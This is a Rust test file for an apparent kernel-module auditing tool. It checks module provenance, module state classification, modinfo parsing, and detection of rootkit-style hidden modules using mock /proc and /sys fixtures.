        let get = |n: &str| p.iter().find(|x| x.name == n).unwrap();
        assert_eq!(get("udf").trust, Trust::Kernel);
        assert_eq!(get("udf").kind, "filesystem");
        assert_eq!(get("vhost_net").trust, Trust::Kernel, "{p:#?}");
        assert_eq!(get("vhost_net").kind, "virtualization");
        assert!(get("vhost_net").why.contains("extra/"), "{}", get("vhost_net").why);
        assert_eq!(get("vendor_drv").trust, Trust::ThirdParty, "a non-kernel package owns it");
        assert_eq!(get("zfs").trust, Trust::ThirdParty);
        // no package lookup at all (an unknown family): the taint decides
        let p = provenance(&root, &inv, &BTreeMap::new());
        assert_eq!(p.iter().find(|x| x.name == "vendor_drv").unwrap().trust, Trust::Kernel);
        for (pkg, kernel) in [
            ("linux-image-6.12.9-amd64", true),
            ("linux-modules-extra-6.8.0-49-generic", true),
            ("kernel-modules-core", true),
            ("kernel", true),
            ("linux", true),
            ("linux-cachyos", true),
            ("proxmox-kernel-6.8.12-4-pve-signed", true),
            ("pve-kernel-5.15.158-2-pve", true),
            ("gentoo-kernel", true),
            ("zfs-dkms", false),
            ("nvidia-kernel-dkms", true),
            ("virtualbox-dkms", false),
        ] {
            assert_eq!(kernel_package(pkg), kernel, "{pkg}");
        }
        for (path, kind) in [
            ("kernel/drivers/net/wireless/intel/iwlwifi/iwlwifi.ko.zst", "wireless"),
            ("kernel/drivers/net/ethernet/intel/e1000e/e1000e.ko", "network driver"),
            ("kernel/net/netfilter/nf_tables.ko", "firewall"),
            ("kernel/net/ipv4/tcp_bbr.ko", "networking"),
            ("kernel/drivers/gpu/drm/i915/i915.ko", "graphics"),
            ("kernel/sound/pci/hda/snd-hda-intel.ko", "sound"),
            ("kernel/arch/x86/kvm/kvm-intel.ko", "virtualization"),
            ("kernel/crypto/aesni-intel.ko", "crypto"),
            ("updates/dkms/zfs.ko", "other"),
        ] {
            assert_eq!(kind_of(path), kind, "{path}");
        }
    }

    /// Each module's state, origin and boot file, and the findings for an unindexed file, a loaded
    /// module without a file, and a boot entry for a missing module.
    #[test]
    fn inventory_states_and_findings() {
        let root = kernel_tree("inv", &[("/proc/sys/kernel/tainted", "12289\n")]); // P | O | E
        let inv = inventory(&root);
        assert_eq!(inv.dir.as_deref(), Some("/lib/modules/6.8.0-49-generic"));
        let st = |n: &str| inv.modules.iter().find(|m| m.name == n).map(|m| (m.state, m.origin)).unwrap_or_else(|| panic!("no {n}"));
        assert_eq!(st("usb_storage"), ("blocked", "in-tree"), "dashes and underscores are the same module");
        assert_eq!(st("pcspkr"), ("blacklisted", "in-tree"));
        assert_eq!(st("udf"), ("blocked", "in-tree"), "module_blacklist= on the command line");
        assert_eq!(st("crc_itu_t"), ("can load", "in-tree"));
        assert_eq!(st("zfs"), ("loaded", "dkms"));
        assert_eq!(st("ext4"), ("built in", "in-tree"));
        assert_eq!(st("ghost"), ("loaded", "no file"));
        assert_eq!(inv.modules.iter().find(|m| m.name == "zfs").unwrap().at_boot, "/etc/modules-load.d/zfs.conf");
        let f = |what: &str| inv.findings.iter().any(|h| h.what.contains(what) || h.place.contains(what));
        assert!(f("rtl_fix"), "unindexed file: {:#?}", inv.findings);
        assert!(f("loaded, with no file"), "{:#?}", inv.findings);
        assert!(f("not_a_module"));
        assert!(!inv.findings.iter().any(|h| h.kind == "taint"), "O and E are accounted for by ghost and zfs");
    }

    /// In sysfs but not /proc/modules is an alert; gone from both leaves only an unaccounted taint
    /// flag.
    #[test]
    fn hidden_modules_and_unaccounted_taint() {
        // Reptile-style: unlinked from the module list, still in sysfs
        let root = kernel_tree("hidden", &[("/sys/module/reptile_mod/initstate", "live\n"), ("/sys/module/reptile_mod/taint", "OE\n"), ("/proc/sys/kernel/tainted", "12288\n")]);
        let v = visibility(&root);
        assert!(v.iter().any(|h| h.level == Level::Alert && h.place == "module reptile_mod"), "{v:#?}");
        // KoviD-style: gone from both lists, only the taint is left
        let root = kernel_tree("taint", &[("/proc/modules", "zfs 6463488 6 - Live 0x0 (PO)\n"), ("/proc/sys/kernel/tainted", "8193\n")]);
        std::fs::remove_dir_all(root.p("/sys/module/ghost")).unwrap();
        std::fs::remove_dir_all(root.p("/sys/module/sysfs_only_ok")).unwrap();
        let v = visibility(&root);
        assert!(v.iter().any(|h| h.kind == "taint" && h.what.starts_with('E')), "{v:#?}");
        assert!(!v.iter().any(|h| h.kind == "hidden"), "{v:#?}");
    }

    /// modinfo output for two files, with a repeated key.
    #[test]
    fn modinfo_blocks() {
        let out = "filename:       /lib/modules/6.8.0/updates/dkms/zfs.ko.zst\nlicense:        CDDL\nsigner:         Build time autogenerated kernel key\nsig_id:         PKCS#7\nfilename:       /lib/modules/6.8.0/extra/x.ko\nalias:          a\nalias:          b\n";
        let v = parse_modinfo(out);
        assert_eq!(v.len(), 2);
        assert_eq!(v[0]["signer"], "Build time autogenerated kernel key");
        assert!(!v[1].contains_key("signer"));
        assert_eq!(v[1]["alias"], "a, b");
    }
}

/// Against a real module tree: `CTRLPANEL_KROOT=/path cargo test -- --ignored real_tree`.
/// The tree is a kernel package unpacked with depmod run on it, plus /proc and /sys files.
#[cfg(test)]
#[test]
#[ignore]
fn real_tree() {
    let Ok(dir) = std::env::var("CTRLPANEL_KROOT") else { return };
    let root = Root(std::path::PathBuf::from(dir));
    let inv = inventory(&root);
    let count = |s: &str| inv.modules.iter().filter(|m| m.state == s).count();
    println!("kernel {} in {:?}: {} modules: {} loaded, {} can load, {} blacklisted, {} blocked, {} built in", inv.release, inv.dir, inv.modules.len(), count("loaded"), count("can load"), count("blacklisted"), count("blocked"), count("built in"));
    for h in inv.settings.iter().chain(&inv.findings) {
        println!("{:7} {:12} {} | {}", h.level.label(), h.kind, h.place, h.what);
    }
    for d in inv.config.iter().filter(|d| d.verdict.is_some()) {
        println!("modprobe.d {} {} {} {:?}", d.place(), d.cmd, d.module, d.verdict);
    }
    let origins: BTreeSet<&str> = inv.modules.iter().map(|m| m.origin).collect();
    println!("origins: {origins:?}");
    assert!(inv.dir.is_some() && inv.modules.len() > 900);
}
